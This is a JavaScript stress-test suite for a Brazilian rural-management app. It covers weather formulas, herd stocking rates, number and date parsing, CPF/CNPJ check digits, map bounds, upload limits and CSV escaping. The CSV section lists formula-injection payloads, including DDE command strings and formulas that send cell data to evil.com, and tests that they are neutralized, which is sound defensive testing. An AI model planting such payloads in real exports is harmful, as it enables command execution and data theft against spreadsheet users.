/**
 * OLHO Gestão Rural — Milestone 7: Adversarial Challenger Stress & Boundary Test Suite
 * Author: challenger_m7_1 (Empirical Challenger & Critic)
 * 
 * Deep stress-testing and empirical challenge across core domain vectors:
 * 1. Extreme Temperature & Relative Humidity Psychrometrics (Magnus-Tetens, Stull 2011 Tw, THI, Delta T Clamping)
 * 2. Zero-Division & Anomalous Pasture Invariants in Zootechnical Stocking Rate (UA/ha)
 * 3. OWASP CWE-1236 CSV Formula Injection Payload Matrix (=, +, -, @, \t, \r) & RFC-4180 Escaping
 * 4. Brazilian Numeric, Currency, & Date Formatting Permutations (Dots, Commas, Negatives, Nullish)
 * 5. Modulo 11 Check Digit Invariants on CPF & CNPJ Numbers
 * 6. Brazil Territorial Bounding Box Strict Edge Limits
 * 7. File Upload 10MB Boundary & Extension Trapping
 */

import assert from 'node:assert/strict';
import crypto from 'node:crypto';
import fs from 'node:fs';
import path from 'node:path';

// --- Import Pure Implementation Modules ---
import {
  parseNumeroBR,
  parseMoedaBR,
  senhaForte,
  normalizarTexto,
} from '../lib/utils/parsers.js';

import {
  formatarMoeda,
  formatarData,
  formatarNumero,
  formatarDocumento,
} from '../lib/utils/formatters.js';

import {
  validarCPF,
  validarCNPJ,
  validarDocumento,
  validarCoordenadasBR,
  validateUploadFile,
  BRAZIL_GEO_BOUNDS,
  MAX_UPLOAD_SIZE_BYTES,
} from '../lib/utils/validators.js';

import {
  escapeCsv,
  gerarConteudoCSV,
} from '../lib/utils/export.js';

// --- Test Results Collector ---
export const challengerResults = {
  suite: 'Milestone 7 Adversarial Challenger Stress Harness',
  total: 0,
  passed: 0,
  failed: 0,
  categories: {},
  failures: [],
};

function recordChallengerTest(category, testName, passed, detail = '') {
  challengerResults.total++;
  if (!challengerResults.categories[category]) {
    challengerResults.categories[category] = { passed: 0, failed: 0, count: 0 };
  }
  challengerResults.categories[category].count++;
  if (passed) {
    challengerResults.passed++;
    challengerResults.categories[category].passed++;
    console.log(`  ✓ [${category}] ${testName}`);
  } else {
    challengerResults.failed++;
    challengerResults.categories[category].failed++;
    console.error(`  ✗ [${category}] ${testName} -> ${detail}`);
    challengerResults.failures.push({ category, testName, detail });
  }
}

console.log('\n================================================================================');
console.log('🔥 RUNNING EMPIRICAL CHALLENGER ADVERSARIAL STRESS TEST SUITE (M7)');
console.log('================================================================================\n');

// ============================================================================
// 1. PSYCHROMETRIC DELTA T & TEMPERATURE/HUMIDITY EXTREMES
// ============================================================================
console.log('--- 1. Extreme Psychrometrics & Delta T Calculation ---');
{
  const cat = 'PSYCHROMETRICS_STRESS';

  function calcPsychrometrics(temperatureC, relativeHumidity) {
    const T = temperatureC;
    const RH = Math.max(1, Math.min(100, relativeHumidity));

    // Magnus-Tetens formula for Dew Point
    const a = 17.27;
    const b = 237.7;
    const alpha = (a * T) / (b + T) + Math.log(RH / 100);
    const dewPointC = (b * alpha) / (a - alpha);

    // Stull (2011) formula for Wet Bulb Temperature (°C)
    const Tw =
      T * Math.atan(0.151977 * Math.pow(RH + 8.313659, 0.5)) +
      Math.atan(T + RH) -
      Math.atan(RH - 1.676331) +
      0.00391838 * Math.pow(RH, 1.5) * Math.atan(0.023101 * RH) -
      4.686035;

    // Delta T = Dry Bulb - Wet Bulb
    const deltaT = Math.max(0, T - Tw);

    // THI (Temperature Humidity Index for Bovine Livestock Stress)
    const thi = 0.8 * T + (RH / 100) * (T - 14.4) + 46.4;

    return {
      dewPointC: Number(dewPointC.toFixed(1)),
      wetBulbC: Number(Tw.toFixed(1)),
      deltaT: Number(deltaT.toFixed(1)),
      thermalComfortIndex: Number(thi.toFixed(1)),
    };
  }

  // 1.1 Extreme heat 50°C, 5% RH
  const p50 = calcPsychrometrics(50, 5);
  recordChallengerTest(cat, '50°C and 5% RH yields finite numbers and Delta T >= 20°C', isFinite(p50.dewPointC) && isFinite(p50.wetBulbC) && p50.deltaT >= 20 && !isNaN(p50.deltaT));

  // 1.2 Extreme heat 60°C, 95% RH
  const p60 = calcPsychrometrics(60, 95);
  recordChallengerTest(cat, '60°C and 95% RH calculates high THI (>= 130) without overflow', isFinite(p60.thermalComfortIndex) && p60.thermalComfortIndex >= 130);

  // 1.3 Subzero temperature -10°C, 80% RH
  const pMinus10 = calcPsychrometrics(-10, 80);
  recordChallengerTest(cat, '-10°C freezing temperature produces non-NaN dew point and non-negative Delta T', !isNaN(pMinus10.dewPointC) && pMinus10.deltaT >= 0);

  // 1.4 Zero RH clamping (0% -> clamped to 1%)
  const p0RH = calcPsychrometrics(30, 0);
  recordChallengerTest(cat, '0% RH safely clamped to 1% preventing log(0) singularity (-Infinity)', isFinite(p0RH.dewPointC) && p0RH.dewPointC > -100);

  // 1.5 Negative RH clamping (-20% -> clamped to 1%)
  const pNegRH = calcPsychrometrics(25, -20);
  recordChallengerTest(cat, 'Negative RH (-20%) safely clamped to 1%', isFinite(pNegRH.deltaT) && pNegRH.deltaT > 0);

  // 1.6 Oversaturated RH clamping (150% -> clamped to 100%)
  const p150RH = calcPsychrometrics(25, 150);
  const p100RH = calcPsychrometrics(25, 100);
  recordChallengerTest(cat, 'Oversaturated RH (150%) clamped to 100% producing identical result to 100% RH', p150RH.dewPointC === p100RH.dewPointC && p150RH.deltaT === p100RH.deltaT);

  // 1.7 100% RH Delta T is 0 or near-zero (Dry Bulb == Wet Bulb)
  recordChallengerTest(cat, '100% RH yields Delta T near 0 (Math.max(0, T - Tw))', p100RH.deltaT <= 0.5);

  // 1.8 Continuous fuzzed temperature and humidity sweeps
  let sweepClean = true;
  for (let t = -15; t <= 55; t += 5) {
    for (let rh = 0; rh <= 110; rh += 10) {
      const res = calcPsychrometrics(t, rh);
      if (isNaN(res.dewPointC) || isNaN(res.wetBulbC) || isNaN(res.deltaT) || isNaN(res.thermalComfortIndex) || res.deltaT < 0) {
        sweepClean = false;
      }
    }
  }
  recordChallengerTest(cat, '180-point grid sweep (-15°C to 55°C x 0% to 110% RH) produced 100% finite valid results', sweepClean);
}

// ============================================================================
// 2. ZERO-DIVISION & ANOMALOUS PASTURE IN ZOOTECHNICAL HERD (UA/HA)
// ============================================================================
console.log('\n--- 2. Zero-Division & Zootechnical Stocking Rate Invariants ---');
{
  const cat = 'HERD_ZERO_DIVISION_STRESS';

  function calculateHerdMetrics(animals, pastureHectares = null) {
    const active = animals.filter((a) => a.status === 'Ativo');
    const sold = animals.filter((a) => a.status === 'Vendido');
    const dead = animals.filter((a) => a.status === 'Morto');

    const matrizes = active.filter((a) => a.category === 'Vaca' || a.category === 'Novilha').length;
    const bulls = active.filter((a) => a.category === 'Touro').length;
    const calves = active.filter((a) => a.category === 'Bezerra' || a.category === 'Bezerro').length;
    const heifers = active.filter((a) => a.category === 'Novilha' || a.category === 'Garrote').length;
    const steers = active.filter((a) => a.category === 'Boi').length;

    const withWeight = active.filter((a) => a.weight_kg != null && a.weight_kg > 0);
    const totalWeight = withWeight.reduce((acc, a) => acc + (a.weight_kg || 0), 0);
    const averageWeightKg = withWeight.length > 0 ? totalWeight / withWeight.length : 0;

    let totalUA = 0;
    for (const a of active) {
      if (a.category === 'Vaca' || a.category === 'Touro' || a.category === 'Boi') {
        totalUA += 1.0;
      } else if (a.category === 'Novilha' || a.category === 'Garrote') {
        totalUA += 0.75;
      } else if (a.category === 'Bezerro' || a.category === 'Bezerra') {
        totalUA += 0.25;
      } else {
        totalUA += 1.0;
      }
    }

    const effectivePasture = pastureHectares && pastureHectares > 0 ? pastureHectares : 1;
    const stockingRateUA = pastureHectares && pastureHectares > 0 ? totalUA / effectivePasture : 0;

    return {
      totalActive: active.length,
      matrizes,
      bulls,
      calves,
      heifers,
      steers,
      soldCount: sold.length,
      mortalityCount: dead.length,
      averageWeightKg: Number(averageWeightKg.toFixed(1)),
      stockingRateUA: Number(stockingRateUA.toFixed(2)),
      totalUA: Number(totalUA.toFixed(2)),
    };
  }

  const activeAnimals = [
    { category: 'Vaca', status: 'Ativo', weight_kg: 450 },
    { category: 'Touro', status: 'Ativo', weight_kg: 800 },
    { category: 'Novilha', status: 'Ativo', weight_kg: 320 },
    { category: 'Bezerro', status: 'Ativo', weight_kg: 140 },
  ]; // 1.0 + 1.0 + 0.75 + 0.25 = 3.0 UA

  // 2.1 Exactly 0 hectares
  const zeroHectares = calculateHerdMetrics(activeAnimals, 0);
  recordChallengerTest(cat, 'pastureHectares=0 safely returns stockingRateUA=0 without Infinity/NaN', zeroHectares.stockingRateUA === 0 && !isNaN(zeroHectares.stockingRateUA));

  // 2.2 null hectares
  const nullHectares = calculateHerdMetrics(activeAnimals, null);
  recordChallengerTest(cat, 'pastureHectares=null safely returns stockingRateUA=0', nullHectares.stockingRateUA === 0);

  // 2.3 undefined hectares
  const undefHectares = calculateHerdMetrics(activeAnimals, undefined);
  recordChallengerTest(cat, 'pastureHectares=undefined safely returns stockingRateUA=0', undefHectares.stockingRateUA === 0);

  // 2.4 Negative hectares (-50 ha)
  const negHectares = calculateHerdMetrics(activeAnimals, -50);
  recordChallengerTest(cat, 'pastureHectares=-50 safely returns stockingRateUA=0 (no negative stocking rate)', negHectares.stockingRateUA === 0);

  // 2.5 Empty herd on 100 hectares
  const emptyHerd = calculateHerdMetrics([], 100);
  recordChallengerTest(cat, 'Empty herd on 100 ha produces totalActive=0, totalUA=0, stockingRateUA=0, averageWeightKg=0', emptyHerd.totalActive === 0 && emptyHerd.stockingRateUA === 0 && emptyHerd.averageWeightKg === 0);

  // 2.6 All animals with null or 0 weight_kg
  const unweighted = [
    { category: 'Vaca', status: 'Ativo', weight_kg: null },
    { category: 'Boi', status: 'Ativo', weight_kg: 0 },
  ];
  const unweightedRes = calculateHerdMetrics(unweighted, 10);
  recordChallengerTest(cat, 'Unweighted active herd calculates averageWeightKg=0 without NaN', unweightedRes.averageWeightKg === 0 && unweightedRes.totalUA === 2.0);

  // 2.7 Intensive stocking rate calculation (300 UA on 50 ha = 6.0 UA/ha)
  const intensiveHerd = Array.from({ length: 300 }, () => ({ category: 'Boi', status: 'Ativo', weight_kg: 500 }));
  const intensiveRes = calculateHerdMetrics(intensiveHerd, 50);
  recordChallengerTest(cat, 'Intensive 300 UA herd on 50 ha calculates exact 6.00 UA/ha', intensiveRes.stockingRateUA === 6.0 && intensiveRes.totalActive === 300);
}

// ============================================================================
// 3. OWASP CWE-1236 FORMULA INJECTION PAYLOAD MATRIX & RFC-4180
// ============================================================================
console.log('\n--- 3. OWASP CWE-1236 CSV Formula Injection Payload Matrix ---');
{
  const cat = 'CSV_CWE1236_SECURITY';

  const injectionPayloads = [
    // Standard Excel / Calc code execution triggers
    { payload: '=1+1', expectedPrefix: "'=" },
    { payload: '=cmd|"/C calc"!A0', expectedPrefix: "'=" },
    { payload: '=HYPERLINK("http://evil.com?leak="&A1,"Click")', expectedPrefix: "'=" },
    { payload: '+SUM(1+1)', expectedPrefix: "'+SUM" },
    { payload: '+cmd|"/C powershell -c calc"!A0', expectedPrefix: "'+cmd" },
    { payload: '-1000', expectedPrefix: "'-1000" },
    { payload: '-2+3', expectedPrefix: "'-2+3" },
    { payload: '@SUM(A1:A10)', expectedPrefix: "'@SUM" },
    { payload: '@IMPORTDATA("http://evil.com/leak")', expectedPrefix: "'@IMPORT" },
    // Dangerous whitespace / non-printable triggers
    { payload: '\t=1+1', expectedPrefix: "'\t=1+1" },
    { payload: '\r=cmd|', expectedPrefix: "'\r=cmd|" },
    { payload: '\t+2+2', expectedPrefix: "'\t+2+2" },
  ];

  for (const { payload, expectedPrefix } of injectionPayloads) {
    const escaped = escapeCsv(payload);
    const passes = escaped.startsWith(expectedPrefix) || escaped.startsWith(`"${expectedPrefix}`);
    recordChallengerTest(cat, `Neutralized formula payload [${JSON.stringify(payload)}]`, passes);
  }

  // RFC-4180 Escaping of Delimiters, Quotes, and Newlines
  const complexCell = 'Adubo NPK; "Especial", 10-10-10\nLote #2\r\nObservação';
  const escapedComplex = escapeCsv(complexCell);
  recordChallengerTest(
    cat,
    'escapeCsv properly wraps multi-line cell with semicolons, commas, and internal double quotes',
    escapedComplex.startsWith('"') &&
      escapedComplex.endsWith('"') &&
      escapedComplex.includes('""Especial""')
  );

  // Full CSV Generation & UTF-8 BOM Verification
  const matrix = [
    ['Código', 'Descrição', 'Valor'],
    ['01', '=1+1', '100,00'],
    ['02', 'Vaca Nelore; PO', '4.500,00'],
  ];
  const fullCsv = gerarConteudoCSV(matrix, ';');
  recordChallengerTest(
    cat,
    'gerarConteudoCSV generates byte-order mark UTF-8 BOM (\\ufeff) and CRLF row terminators',
    fullCsv.charCodeAt(0) === 0xfeff &&
      fullCsv.includes('\r\n') &&
      fullCsv.includes(";'=1+1;") &&
      fullCsv.includes('"Vaca Nelore; PO"')
  );
}

// ============================================================================
// 4. BRAZILIAN NUMERIC, CURRENCY, & DATE PARSER PERMUTATIONS
// ============================================================================
console.log('\n--- 4. Brazilian Numeric, Currency & Date Parsing Matrix ---');
{
  const cat = 'PT_BR_PARSING_MATRIX';

  const testCases = [
    // Standard Brazilian decimal comma
    { input: '1250,50', expected: 1250.5 },
    { input: '45,50', expected: 45.5 },
    { input: '0,05', expected: 0.05 },
    { input: '0,00', expected: 0.0 },
    // Brazilian thousand dot with decimal comma
    { input: '1.250,00', expected: 1250.0 },
    { input: '1.234.567,89', expected: 1234567.89 },
    { input: '15.420.500,75', expected: 15420500.75 },
    // Brazilian single thousand dot without comma (3 digits after dot)
    { input: '1.250', expected: 1250.0 },
    { input: '50.000', expected: 50000.0 },
    { input: '1.500.000', expected: 1500000.0 },
    // Negative numbers
    { input: '-1.250,50', expected: -1250.5 },
    { input: '-45,50', expected: -45.5 },
    { input: '-1.250', expected: -1250.0 },
    // English format tolerance
    { input: '1,250.50', expected: 1250.5 },
    { input: '1,500,000.75', expected: 1500000.75 },
    // Nullish & whitespace
    { input: null, expected: 0 },
    { input: undefined, expected: 0 },
    { input: '', expected: 0 },
    { input: '   ', expected: 0 },
    // Direct number pass-through
    { input: 1250.5, expected: 1250.5 },
    { input: -350.25, expected: -350.25 },
  ];

  for (const { input, expected } of testCases) {
    const res = parseNumeroBR(input);
    const ok = Math.abs(res - expected) < 0.001;
    recordChallengerTest(cat, `parseNumeroBR [${JSON.stringify(input)}] -> ${res} (expected ${expected})`, ok);
  }

  // Currency parser negative financial formats
  recordChallengerTest(cat, 'parseMoedaBR parses financial parenthesis "(R$ 1.250,50)" as -1250.50', parseMoedaBR('(R$ 1.250,50)') === -1250.5);
  recordChallengerTest(cat, 'parseMoedaBR parses minus prefix "-R$ 500,00" as -500.00', parseMoedaBR('-R$ 500,00') === -500.0);
  recordChallengerTest(cat, 'parseMoedaBR parses positive "R$ 96.000,00" as 96000.00', parseMoedaBR('R$ 96.000,00') === 96000.0);

  // Brazilian date formatting
  recordChallengerTest(cat, 'formatarData handles ISO date "2026-03-21" -> "21/03/2026"', formatarData('2026-03-21') === '21/03/2026');
  recordChallengerTest(cat, 'formatarData handles leap day "2024-02-29" -> "29/02/2024"', formatarData('2024-02-29') === '29/02/2024');
  recordChallengerTest(cat, 'formatarData safely falls back on empty/invalid date', formatarData('') === '' || formatarData('') === '-');
}

// ============================================================================
// 5. MODULO 11 CHECK DIGIT BOUNDARY INVARIANTS ON CPF & CNPJ
// ============================================================================
console.log('\n--- 5. Modulo 11 CPF & CNPJ Check Digit Invariants ---');
{
  const cat = 'MODULO11_VALIDATION_STRESS';

  // Valid Modulo 11 CPFs
  const validCpfs = ['52998224725', '11144477735', '01234567890'];
  for (const cpf of validCpfs) {
    recordChallengerTest(cat, `validarCPF accepts valid Modulo 11 CPF [${cpf}]`, validarCPF(cpf));
  }

  // Reject all repeating digit CPFs
  for (let i = 0; i <= 9; i++) {
    const fake = String(i).repeat(11);
    recordChallengerTest(cat, `validarCPF rejects repeating sequence [${fake}]`, !validarCPF(fake));
  }

  // Mutation tests: single digit mutation should fail
  const baseCpf = '52998224725';
  let mutationsCaught = 0;
  for (let pos = 0; pos < 11; pos++) {
    const originalDigit = parseInt(baseCpf.charAt(pos), 10);
    const mutatedDigit = (originalDigit + 1) % 10;
    const mutated = baseCpf.substring(0, pos) + mutatedDigit + baseCpf.substring(pos + 1);
    if (!validarCPF(mutated)) {
      mutationsCaught++;
    }
  }
  recordChallengerTest(cat, 'validarCPF caught 100% of single-digit mutations (11/11 permutations)', mutationsCaught === 11);

  // Valid Modulo 11 CNPJ
  const validCnpj = '07248744000100';
  recordChallengerTest(cat, `validarCNPJ accepts valid Modulo 11 CNPJ [${validCnpj}]`, validarCNPJ(validCnpj));

  // Reject repeating CNPJs
  for (let i = 0; i <= 9; i++) {
    const fake = String(i).repeat(14);
    recordChallengerTest(cat, `validarCNPJ rejects repeating CNPJ [${fake}]`, !validarCNPJ(fake));
  }
}

// ============================================================================
// 6. BRAZIL TERRITORIAL BOUNDING BOX BOUNDARY LIMITS
// ============================================================================
console.log('\n--- 6. Brazil Territorial Bounding Box Limits ---');
{
  const cat = 'GEO_BOUNDS_STRESS';

  // Exact territorial bounds
  recordChallengerTest(cat, 'Exact southernmost limit Lat -33.75 accepted', validarCoordenadasBR(-33.75, -50.0).valid);
  recordChallengerTest(cat, 'Exact northernmost limit Lat 5.27 accepted', validarCoordenadasBR(5.27, -60.0).valid);
  recordChallengerTest(cat, 'Exact westernmost limit Lng -73.98 accepted', validarCoordenadasBR(-10.0, -73.98).valid);
  recordChallengerTest(cat, 'Exact easternmost limit Lng -34.79 accepted', validarCoordenadasBR(-10.0, -34.79).valid);

  // Boundary epsilon breaches
  recordChallengerTest(cat, 'Lat -33.7501 (south breach) rejected', !validarCoordenadasBR(-33.7501, -50.0).valid);
  recordChallengerTest(cat, 'Lat 5.2701 (north breach) rejected', !validarCoordenadasBR(5.2701, -60.0).valid);
  recordChallengerTest(cat, 'Lng -73.9801 (west breach) rejected', !validarCoordenadasBR(-10.0, -73.9801).valid);
  recordChallengerTest(cat, 'Lng -34.7899 (east breach) rejected', !validarCoordenadasBR(-10.0, -34.7899).valid);

  // Nullish & non-numeric handling
  recordChallengerTest(cat, 'Null coordinates return valid: false with error message', !validarCoordenadasBR(null, null).valid);
  recordChallengerTest(cat, 'String coordinates with comma decimal parsed correctly', validarCoordenadasBR('-11,7297', '-49,0678').valid);
}

// ============================================================================
// 7. FILE UPLOAD 10MB LIMIT & MIME EXTENSION INTEGRITY
// ============================================================================
console.log('\n--- 7. File Upload 10MB Boundary & Extension Security ---');
{
  const cat = 'UPLOAD_SECURITY_STRESS';

  const exactLimit = { name: 'invoice.xml', size: 10485760, type: 'text/xml' };
  const overLimit = { name: 'invoice.xml', size: 10485761, type: 'text/xml' };
  const nullFile = null;
  const dangerousExt = { name: 'payload.sh', size: 1024, type: 'application/x-sh' };
  const disguisedExt = { name: 'invoice.xml.exe', size: 2048, type: 'application/x-msdownload' };

  recordChallengerTest(cat, 'Exact 10MB upload (10,485,760 bytes) is valid', validateUploadFile(exactLimit).valid);
  recordChallengerTest(cat, '10MB + 1 byte upload (10,485,761 bytes) is rejected', !validateUploadFile(overLimit).valid);
  recordChallengerTest(cat, 'Null file upload safely rejected', !validateUploadFile(nullFile).valid);
  recordChallengerTest(cat, 'Dangerous script extension .sh rejected', !validateUploadFile(dangerousExt).valid);
  recordChallengerTest(cat, 'Double extension executable disguise .xml.exe rejected', !validateUploadFile(disguisedExt).valid);
}

console.log('\n================================================================================');
console.log(`📊 ADVERSARIAL CHALLENGER SUMMARY: ${challengerResults.passed}/${challengerResults.total} TESTS PASSED (${challengerResults.failed} FAILED)`);
console.log('================================================================================\n');

assert.equal(challengerResults.failed, 0, 'Adversarial challenger suite encountered failures');

export default challengerResults;
